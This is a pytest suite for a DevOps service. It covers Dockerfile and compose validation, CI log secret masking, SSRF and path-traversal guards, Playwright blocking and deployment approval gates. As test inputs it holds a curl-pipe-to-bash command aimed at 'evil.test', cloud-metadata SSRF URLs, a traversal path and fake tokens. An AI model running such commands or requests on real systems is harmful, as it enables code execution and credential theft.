"""Tests for DevOps inspection, IaC generation, CI/CD intelligence, Playwright, and API gates."""

from __future__ import annotations

import json
from pathlib import Path
from typing import Any

import pytest

from devops.browser_testing.playwright_runner import (
    check_playwright_capability,
    compare_screenshots,
    run_browser_checks,
)
from devops.ci_cd.inspector import (
    analyze_ci_logs,
    inspect_workflow_files,
    mask_sensitive_log_data,
)
from devops.deployment.detector import detect_application
from devops.deployment.iac_configs import (
    SUPPORTED_PROVIDERS,
    generate_provider_config,
    validate_provider_config,
)
from devops.deployment.validators import (
    validate_api_urls,
    validate_build_command,
    validate_cors_config,
    validate_deployment_config,
    validate_oauth_redirect_urls,
)
from devops.docker.inspector import (
    generate_docker_compose,
    generate_dockerfile,
    validate_docker_compose,
    validate_dockerfile,
)
from devops.health.checker import is_disallowed_ip, validate_external_url
from devops.rollback.manager import (
    evaluate_approval_gate,
    validate_deployment_history,
    validate_rollback_operation,
)
from devops.service import DevOpsService
from shared.enums import ApprovalStatus, DeploymentStatus, EvidenceStatus


def test_devops_inspect_and_approval_gated_proposals(tmp_path: Path) -> None:
    (tmp_path / "Dockerfile").write_text("FROM python:3.12-slim\n", encoding="utf-8")
    service = DevOpsService()
    info = service.inspect_repository("proj_ops_1", tmp_path)
    assert info["docker"]["dockerfiles"] == ["Dockerfile"]

    pr = service.prepare_pull_request_proposal(
        "proj_ops_1",
        branch_name="feature/devops-ci",
        title="Add CI workflow",
        body="Prepared PR body",
    )
    assert pr.requires_approval is True
    assert pr.deployment_status == DeploymentStatus.PREPARED

    deploy = service.prepare_deployment_plan("proj_ops_1", "docker", environment="production")
    assert deploy.requires_approval is True
    assert deploy.deployment_status == DeploymentStatus.PREPARED
    assert deploy.details["deployed"] is False


def test_detect_application_fullstack_and_services(tmp_path: Path) -> None:
    backend = tmp_path / "backend"
    frontend = tmp_path / "frontend"
    backend.mkdir()
    frontend.mkdir()
    (backend / "requirements.txt").write_text(
        "fastapi==0.115.0\npsycopg[binary]==3.2.0\nredis==5.2.0\n",
        encoding="utf-8",
    )
    (backend / "app").mkdir()
    (backend / "app" / "main.py").write_text("from fastapi import FastAPI\napp = FastAPI()\n", encoding="utf-8")
    (frontend / "package.json").write_text(
        json.dumps(
            {
                "name": "web-ui",
                "dependencies": {"react": "^18.3.0", "@supabase/supabase-js": "^2.0.0"},
                "devDependencies": {"vite": "^5.0.0", "typescript": "^5.6.0"},
                "scripts": {"build": "vite build"},
            }
        ),
        encoding="utf-8",
    )
    (tmp_path / ".env.example").write_text("DATABASE_URL=\nNEON_API_KEY=\n", encoding="utf-8")

    profile = detect_application(tmp_path)
    assert profile["detected"] is True
    assert profile["app_type"] == "fullstack"
    frameworks = {app["framework"] for app in profile["applications"]}
    assert "fastapi" in frameworks
    assert "react-vite" in frameworks
    assert {"postgresql", "neon", "supabase", "redis"}.issubset(set(profile["services"]))
    assert profile["deployed"] is False


def test_detect_application_nextjs_go_and_static(tmp_path: Path) -> None:
    next_dir = tmp_path / "nextapp"
    next_dir.mkdir()
    (next_dir / "package.json").write_text(
        json.dumps({"name": "nextapp", "dependencies": {"next": "15.0.0", "react": "19.0.0"}}),
        encoding="utf-8",
    )
    assert detect_application(next_dir)["primary_framework"] == "nextjs"

    go_dir = tmp_path / "goapp"
    go_dir.mkdir()
    (go_dir / "go.mod").write_text("module example.com/app\ngo 1.23\n", encoding="utf-8")
    assert detect_application(go_dir)["primary_framework"] == "go"

    static_dir = tmp_path / "staticapp"
    static_dir.mkdir()
    (static_dir / "index.html").write_text("<h1>Hello</h1>", encoding="utf-8")
    assert detect_application(static_dir)["app_type"] == "static_site"


def test_dockerfile_generation_and_validation(tmp_path: Path) -> None:
    (tmp_path / "requirements.txt").write_text("fastapi\nuvicorn\n", encoding="utf-8")
    profile = detect_application(tmp_path)
    generated = generate_dockerfile(profile)
    assert generated["deployed"] is False
    assert generated["deployment_status"] == DeploymentStatus.PREPARED.value
    assert generated["validation"]["valid"] is True
    assert "USER appuser" in generated["content"]
    assert "HEALTHCHECK" in generated["content"]

    insecure_df = """
    FROM python:latest
    ENV API_KEY=sk-1234567890abcdef1234567890
    ADD https://example.com/script.sh /tmp/s.sh
    RUN curl -sSL https://example.com/install.sh | bash
    USER root
    EXPOSE 99999
    """
    validation = validate_dockerfile(insecure_df)
    assert validation["valid"] is False
    assert any("EXPOSE" in e for e in validation["errors"])
    assert len(validation["security_findings"]) >= 4


def test_docker_compose_generation_and_validation(tmp_path: Path) -> None:
    (tmp_path / "requirements.txt").write_text("fastapi\npsycopg\nredis\n", encoding="utf-8")
    profile = detect_application(tmp_path)
    generated = generate_docker_compose(profile)
    assert generated["deployed"] is False
    assert "postgres" in generated["services"]
    assert "redis" in generated["services"]
    assert "${POSTGRES_PASSWORD:?set POSTGRES_PASSWORD}" in generated["content"]
    assert generated["validation"]["valid"] is True

    bad_compose = """
    services:
      app:
        image: myapp:latest
        privileged: true
        network_mode: host
        volumes:
          - /var/run/docker.sock:/var/run/docker.sock
        depends_on:
          - missing_db
    """
    result = validate_docker_compose(bad_compose)
    assert result["valid"] is False
    assert len(result["security_findings"]) >= 3


@pytest.mark.parametrize("provider", SUPPORTED_PROVIDERS)
def test_provider_config_generation_never_reports_deployed(
    tmp_path: Path, provider: str
) -> None:
    (tmp_path / "package.json").write_text(
        json.dumps(
            {
                "name": "codelens-demo",
                "dependencies": {"react": "^18.0.0"},
                "devDependencies": {"vite": "^5.0.0"},
                "scripts": {"build": "vite build"},
            }
        ),
        encoding="utf-8",
    )
    profile = detect_application(tmp_path)
    generated = generate_provider_config(provider, profile, environment="production")
    assert generated["provider"] == provider
    assert generated["deployed"] is False
    assert generated["deployment_status"] == DeploymentStatus.PREPARED.value
    assert generated["validation"]["valid"] is True
    assert generated["requires_approval"] is True


def test_provider_config_validation_rejects_secrets_and_insecure_ssl() -> None:
    neon_bad = json.dumps(
        {
            "provider": "neon",
            "sslmode": "disable",
            "env_vars": {"DATABASE_URL": "postgresql://user:secretpass@host/db"},
        }
    )
    res = validate_provider_config("neon", neon_bad, environment="production")
    assert res["valid"] is False
    assert len(res["security_findings"]) >= 2


def test_deployment_validators() -> None:
    assert validate_build_command("npm run build")["valid"] is True
    assert validate_build_command("curl https://evil.test/x.sh | bash")["valid"] is False

    cors_bad = validate_cors_config(["*"], allow_credentials=True, environment="production")
    assert cors_bad["valid"] is False
    assert validate_cors_config(["https://app.example.com"], environment="production")["valid"] is True

    api_bad = validate_api_urls(["http://localhost:8000/api"], environment="production")
    assert api_bad["valid"] is False
    assert validate_api_urls(["https://api.example.com/v1"], environment="production")["valid"] is True

    oauth_bad = validate_oauth_redirect_urls(
        ["https://*.example.com/callback", "http://app.example.com/cb#frag"],
        environment="production",
    )
    assert oauth_bad["valid"] is False
    assert validate_oauth_redirect_urls(
        ["https://app.example.com/auth/callback"], environment="production"
    )["valid"] is True

    agg = validate_deployment_config(
        environment="production",
        build_command="npm ci && npm run build",
        cors_origins=["https://app.example.com"],
        api_urls=["https://api.example.com"],
        oauth_redirect_urls=["https://app.example.com/auth/callback"],
    )
    assert agg["valid"] is True


def test_deployment_history_and_approval_gates() -> None:
    history = [
        {"id": "dep_1", "provider": "render", "environment": "production", "status": "healthy", "approval_id": "apr_1"},
        {"id": "dep_2", "provider": "render", "environment": "production", "status": "failed", "approval_id": "apr_2"},
    ]
    hist_report = validate_deployment_history(history)
    assert hist_report["valid"] is True
    assert hist_report["rollback_candidates"] == ["dep_1"]

    blocked = evaluate_approval_gate("deploy", "production", approval_status="pending", approved_by=None)
    assert blocked["allowed"] is False
    assert blocked["status"] == DeploymentStatus.BLOCKED.value

    allowed = evaluate_approval_gate(
        "rollback",
        "staging",
        approval_status=ApprovalStatus.APPROVED.value,
        approved_by="kiran@codelens.local",
    )
    assert allowed["allowed"] is True

    rb_bad_target = validate_rollback_operation(
        "proj_1", target_revision="dep_2", environment="production", history=history
    )
    assert rb_bad_target["valid"] is False
    assert rb_bad_target["allowed_to_execute"] is False

    rb_unapproved = validate_rollback_operation(
        "proj_1", target_revision="dep_1", environment="production", history=history
    )
    assert rb_unapproved["valid"] is True
    assert rb_unapproved["allowed_to_execute"] is False

    rb_approved = validate_rollback_operation(
        "proj_1",
        target_revision="dep_1",
        environment="production",
        history=history,
        approval_status=ApprovalStatus.APPROVED.value,
        approved_by="kiran@codelens.local",
    )
    assert rb_approved["allowed_to_execute"] is True


def test_workflow_inspection_and_ci_log_classification(tmp_path: Path) -> None:
    wf_dir = tmp_path / ".github" / "workflows"
    wf_dir.mkdir(parents=True)
    (wf_dir / "ci.yml").write_text(
        """
name: CI
on: [push]
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - run: echo "${{ secrets.API_TOKEN }}"
""",
        encoding="utf-8",
    )
    wf_report = inspect_workflow_files(tmp_path)
    assert wf_report["ci_configured"] is True
    assert len(wf_report["security_warnings"]) >= 2

    raw_token = "ghp_" + "1234567890abcdefghijklmnopqrstuv"  # noqa: S105
    db_pass = "SuperSecret" + "DbPassword123"  # noqa: S105
    log_text = "\n".join(
        [
            f"GITHUB_TOKEN={raw_token}",
            f"DATABASE_URL=postgresql://admin:{db_pass}@db.example.com:5432/app",
            "ModuleNotFoundError: No module named 'pydantic_settings'",
            "FAILED tests/test_auth.py::test_login - AssertionError: 401 != 200",
            "error TS2322: Type 'string' is not assignable to type 'number'.",
            "ERROR: Missing required environment variable JWT_SECRET",
            "Fly.io deployment failed: health check failed on port 8000",
        ]
    )
    masked = mask_sensitive_log_data(log_text)
    assert raw_token not in masked
    assert db_pass not in masked
    assert "[REDACTED" in masked

    analysis = analyze_ci_logs(log_text, job_name="build-and-deploy")
    assert analysis["failure_detected"] is True
    assert analysis["secrets_redacted"] is True
    assert raw_token not in analysis["masked_log_preview"]
    assert db_pass not in analysis["masked_log_preview"]
    assert {"dependency", "testing", "build", "configuration", "deployment"}.issubset(
        set(analysis["categories"])
    )


def test_ssrf_guard_blocks_internal_and_metadata_targets() -> None:
    assert is_disallowed_ip("127.0.0.1") is True
    assert is_disallowed_ip("10.0.0.5") is True
    assert is_disallowed_ip("169.254.169.254") is True
    assert is_disallowed_ip("::ffff:127.0.0.1") is True
    assert is_disallowed_ip("93.184.216.34") is False

    for bad_url in (
        "http://localhost:8000/health",
        "http://127.0.0.1:5432/",
        "http://169.254.169.254/latest/meta-data/",
        "http://metadata.google.internal/computeMetadata/v1/",
        "ftp://example.com/file",
        "https://user:pass@example.com/",
    ):
        ok, err, _ = validate_external_url(bad_url, resolve_dns=False)
        assert ok is False, f"Expected SSRF guard to block {bad_url}"
        assert err


def test_screenshot_comparison_and_path_traversal_guard(tmp_path: Path) -> None:
    a = tmp_path / "base.png"
    b = tmp_path / "curr.png"
    a.write_bytes(b"same-image-bytes")
    b.write_bytes(b"same-image-bytes")
    same = compare_screenshots("base.png", "curr.png", allowed_dir=tmp_path)
    assert same["compared"] is True
    assert same["identical"] is True
    assert same["regression_detected"] is False

    traversal = compare_screenshots("../escape.png", "curr.png", allowed_dir=tmp_path)
    assert traversal["compared"] is False
    assert traversal["status"] == EvidenceStatus.BLOCKED.value


@pytest.mark.asyncio
async def test_playwright_runner_blocks_ssrf_and_unauthorized_auth() -> None:
    ssrf_res = await run_browser_checks("http://127.0.0.1:8080")
    assert ssrf_res["executed"] is False
    assert ssrf_res["status"] == EvidenceStatus.BLOCKED.value

    unauth_res = await run_browser_checks(
        "https://93.184.216.34/",
        url_validator=lambda _u: (True, None, ["93.184.216.34"]),
        auth_config={
            "authorized": False,
            "login_url": "https://93.184.216.34/login",
            "username_selector": "#user",
            "password_selector": "#pass",
            "submit_selector": "#submit",
            "username": "u",
            "password": "p",
        },
    )
    assert unauth_res["executed"] is False
    assert unauth_res["status"] == EvidenceStatus.BLOCKED.value

    cap = check_playwright_capability("https://example.com")
    assert cap["executed"] is False


@pytest.mark.asyncio
async def test_playwright_runner_isolated_mock_execution_and_cleanup(tmp_path: Path) -> None:
    closed: list[str] = []

    class FakeRequest:
        def __init__(self, url: str) -> None:
            self.url = url

    class FakeRoute:
        def __init__(self, url: str) -> None:
            self.request = FakeRequest(url)
            self.aborted = False

        async def abort(self) -> None:
            self.aborted = True

        async def continue_(self) -> None:
            pass

    class FakeConsoleMsg:
        type = "error"

        def text(self) -> str:
            return "TypeError: Cannot read properties of undefined"

    class FakeResponse:
        status = 200
        url = "https://93.184.216.34/"

    class FakePage:
        def __init__(self, ctx: FakeContext) -> None:
            self.ctx = ctx
            self.url = "https://93.184.216.34/"
            self._handlers: dict[str, Any] = {}

        def on(self, event: str, handler: Any) -> None:
            self._handlers[event] = handler

        async def goto(self, url: str, **_kwargs: Any) -> FakeResponse:
            self.url = url
            blocked_route = FakeRoute("http://127.0.0.1/internal-secret")
            await self.ctx.route_handler(blocked_route)
            assert blocked_route.aborted is True
            self._handlers["console"](FakeConsoleMsg())
            self._handlers["pageerror"](RuntimeError("Uncaught boom"))
            return FakeResponse()

        async def title(self) -> str:
            return "Demo App"

        async def evaluate(self, script: str) -> Any:
            if "querySelectorAll" in script:
                return ["https://93.184.216.34/broken", "http://127.0.0.1/internal"]
            return "Unhandled Runtime Error on dashboard"

        async def content(self) -> str:
            return "<html><body>Unhandled Runtime Error on dashboard</body></html>"

        async def screenshot(self, path: str, **_kwargs: Any) -> None:
            Path(path).write_bytes(b"fake-png-bytes")

        async def close(self) -> None:
            closed.append("page")

    class FakeContext:
        def __init__(self) -> None:
            self.route_handler: Any = None

        async def route(self, _pattern: str, handler: Any) -> None:
            self.route_handler = handler

        async def new_page(self) -> FakePage:
            return FakePage(self)

        async def close(self) -> None:
            closed.append("context")

    class FakeBrowser:
        def __init__(self) -> None:
            self.context = FakeContext()

        async def new_context(self, **_kwargs: Any) -> FakeContext:
            return self.context

        async def close(self) -> None:
            closed.append("browser")

    class FakeChromium:
        async def launch(self, **_kwargs: Any) -> FakeBrowser:
            return FakeBrowser()

    class FakePW:
        chromium = FakeChromium()

    class FakePWManager:
        async def __aenter__(self) -> FakePW:
            return FakePW()

        async def __aexit__(self, *_args: Any) -> None:
            closed.append("playwright")

    def fake_validator(url: str) -> tuple[bool, str | None, list[str]]:
        if "127.0.0.1" in url:
            return False, "Blocked internal address.", []
        return True, None, ["93.184.216.34"]

    async def fake_link_probe(url: str) -> dict[str, Any]:
        return {"url": url, "reachable": True, "status_code": 404}

    result = await run_browser_checks(
        "https://93.184.216.34/",
        playwright_factory=FakePWManager,
        url_validator=fake_validator,
        link_prober=fake_link_probe,
        screenshot_name="home.png",
        screenshot_dir=tmp_path,
    )
    assert result["executed"] is True
    assert result["status"] == EvidenceStatus.RUNTIME_VERIFIED.value
    assert result["console_errors"]
    assert result["js_errors"]
    assert any(err["type"] == "nextjs_runtime_error" for err in result["ui_errors"])
    assert len(result["broken_links"]) == 2
    assert result["screenshot"]["captured"] is True
    assert closed == ["page", "context", "browser", "playwright"]


@pytest.mark.asyncio
async def test_playwright_runner_blocks_redirect_hops_and_websockets() -> None:
    blocked_ws_closed = False
    redirect_aborted = False

    class FakeRedirectResp:
        def __init__(self, status: int, headers: dict[str, str]) -> None:
            self.status = status
            self.headers = headers

    class FakeRedirectRoute:
        def __init__(self, url: str) -> None:
            self.request = type("Req", (), {"url": url})()

        async def fetch(self, **_kwargs: Any) -> FakeRedirectResp:
            return FakeRedirectResp(302, {"location": "http://169.254.169.254/latest/meta-data/"})

        async def fulfill(self, **_kwargs: Any) -> None:
            raise AssertionError("Disallowed redirect must not be fulfilled")

        async def abort(self) -> None:
            nonlocal redirect_aborted
            redirect_aborted = True

        async def continue_(self) -> None:
            raise AssertionError("Must validate redirect hop via fetch")

    class FakeWSRoute:
        url = "ws://127.0.0.1:9000/socket"

        async def close(self) -> None:
            nonlocal blocked_ws_closed
            blocked_ws_closed = True

        def connect_to_server(self) -> None:
            raise AssertionError("Disallowed WebSocket must not connect")

    class FakePage:
        def __init__(self, ctx: FakeContext) -> None:
            self.ctx = ctx
            self.url = "https://93.184.216.34/"

        def on(self, _event: str, _handler: Any) -> None:
            pass

        async def goto(self, url: str, **_kwargs: Any) -> Any:
            self.url = url
            await self.ctx.http_handler(FakeRedirectRoute(url))
            await self.ctx.ws_handler(FakeWSRoute())
            return type("Resp", (), {"status": 200, "url": url})()

        async def title(self) -> str:
            return "Redirect Test"

        async def evaluate(self, _script: str) -> str:
            return "ok"

        async def content(self) -> str:
            return "<html><body>ok</body></html>"

        async def close(self) -> None:
            pass

    class FakeContext:
        def __init__(self) -> None:
            self.http_handler: Any = None
            self.ws_handler: Any = None

        async def route(self, _pattern: str, handler: Any) -> None:
            self.http_handler = handler

        async def route_web_socket(self, _pattern: str, handler: Any) -> None:
            self.ws_handler = handler

        async def new_page(self) -> FakePage:
            return FakePage(self)

        async def close(self) -> None:
            pass

    class FakeBrowser:
        async def new_context(self, **_kwargs: Any) -> FakeContext:
            return FakeContext()

        async def close(self) -> None:
            pass

    class FakeChromium:
        async def launch(self, **_kwargs: Any) -> FakeBrowser:
            return FakeBrowser()

    class FakePW:
        chromium = FakeChromium()

    class FakePWManager:
        async def __aenter__(self) -> FakePW:
            return FakePW()

        async def __aexit__(self, *_args: Any) -> None:
            pass

    def validator(url: str) -> tuple[bool, str | None, list[str]]:
        if "169.254.169.254" in url or "127.0.0.1" in url:
            return False, "Blocked internal target.", []
        return True, None, ["93.184.216.34"]

    result = await run_browser_checks(
        "https://93.184.216.34/",
        check_links=False,
        playwright_factory=FakePWManager,
        url_validator=validator,
    )
    assert redirect_aborted is True
    assert blocked_ws_closed is True
    assert len(result["blocked_requests"]) == 2
    assert any("Redirect blocked" in item["reason"] for item in result["blocked_requests"])
    assert any("WebSocket blocked" in item["reason"] for item in result["blocked_requests"])


def test_deployment_and_github_endpoints_auth_and_approval_gates(tmp_path: Path) -> None:
    pytest.importorskip("fastapi")
    from fastapi.testclient import TestClient
    from sqlalchemy.orm import Session

    from backend.app.core.storage import FileStorageService
    from backend.app.database.session import Base, create_db_engine, get_db, get_session_factory
    from backend.app.dependencies.services import get_import_manager, get_project_service
    from backend.app.main import create_app
    from backend.app.projects.service import ProjectService
    from backend.app.repository.service import RepositoryImportManager

    db_file = tmp_path / "devops_api.sqlite"
    engine = create_db_engine(f"sqlite:///{db_file}")
    Base.metadata.create_all(bind=engine)
    session_factory = get_session_factory(engine)
    storage = FileStorageService(storage_root=tmp_path / "storage")
    app = create_app()

    def override_db():
        db: Session = session_factory()
        try:
            yield db
        finally:
            db.close()

    app.dependency_overrides[get_db] = override_db
    app.dependency_overrides[get_project_service] = lambda: ProjectService(storage)
    app.dependency_overrides[get_import_manager] = lambda: RepositoryImportManager(
        storage=storage, project_service=ProjectService(storage)
    )

    with TestClient(app) as client:
        # Unauthenticated requests must be rejected.
        assert client.post("/api/v1/deployment/detect", json={"project_id": "proj_abc"}).status_code == 401
        assert client.post("/api/v1/github/logs/analyze", json={"project_id": "proj_abc", "log_text": "x"}).status_code == 401

        reg = client.post(
            "/api/v1/auth/register",
            json={
                "email": "kiran-devops@codelens.local",
                "full_name": "Kiran DevOps",
                "password": "StrongPassword123!",
            },
        )
        assert reg.status_code == 201
        headers = {"Authorization": f"Bearer {reg.json()['access_token']}"}

        proj_dir = tmp_path / "sample_app"
        proj_dir.mkdir()
        (proj_dir / "requirements.txt").write_text("fastapi\n", encoding="utf-8")
        created = client.post(
            "/api/v1/projects",
            headers=headers,
            json={
                "name": "DevOps Sample",
                "source_type": "local_directory",
                "source_uri": str(proj_dir),
            },
        )
        assert created.status_code in {200, 201}
        project_id = created.json()["id"]

        # Production prepare creates a pending approval; execute must be blocked until approved.
        prep = client.post(
            "/api/v1/deployment/prepare",
            headers=headers,
            json={"project_id": project_id, "provider": "render", "environment": "production"},
        )
        assert prep.status_code == 200
        assert prep.json()["deployment_status"] == DeploymentStatus.PREPARED.value

        hist = client.get(f"/api/v1/deployment/history/{project_id}", headers=headers)
        assert hist.status_code == 200
        deployment_id = hist.json()["deployments"][0]["id"]
        approval_id = hist.json()["deployments"][0]["approval_id"]

        exec_blocked = client.post(
            "/api/v1/deployment/execute",
            headers=headers,
            json={"project_id": project_id, "deployment_id": deployment_id},
        )
        assert exec_blocked.status_code == 403

        # Approve and re-check execution gate (still deployed=False, never fabricated).
        decide = client.post(
            f"/api/v1/deployment/approvals/{approval_id}/decide",
            headers=headers,
            json={"decision": "approved", "comment": "Reviewed configs"},
        )
        assert decide.status_code == 200

        exec_ok = client.post(
            "/api/v1/deployment/execute",
            headers=headers,
            json={"project_id": project_id, "deployment_id": deployment_id},
        )
        assert exec_ok.status_code == 200
        assert exec_ok.json()["approval_verified"] is True
        assert exec_ok.json()["deployed"] is False

        replay = client.post(
            "/api/v1/deployment/execute",
            headers=headers,
            json={"project_id": project_id, "deployment_id": deployment_id},
        )
        assert replay.status_code == 403
        reapprove = client.post(
            f"/api/v1/deployment/approvals/{approval_id}/decide",
            headers=headers,
            json={"decision": "approved"},
        )
        assert reapprove.status_code == 409
        wrong_approval = client.post(
            "/api/v1/deployment/execute",
            headers=headers,
            json={"project_id": project_id, "deployment_id": deployment_id, "approval_id": "other"},
        )
        assert wrong_approval.status_code == 403

        # SSRF blocked on browser-test endpoint.
        bt = client.post(
            "/api/v1/deployment/browser-test",
            headers=headers,
            json={"project_id": project_id, "target_url": "http://169.254.169.254/latest/meta-data/"},
        )
        assert bt.status_code == 200
        assert bt.json()["status"] == EvidenceStatus.BLOCKED.value

        # CI log analysis masks secrets.
        log_resp = client.post(
            "/api/v1/github/logs/analyze",
            headers=headers,
            json={
                "project_id": project_id,
                "log_text": "GITHUB_TOKEN=ghp_1234567890abcdefghijklmnopqrstuv\nModuleNotFoundError: No module named 'httpx'",
            },
        )
        assert log_resp.status_code == 200
        assert log_resp.json()["primary_category"] == "dependency"
        assert "ghp_1234567890" not in log_resp.json()["masked_log_preview"]
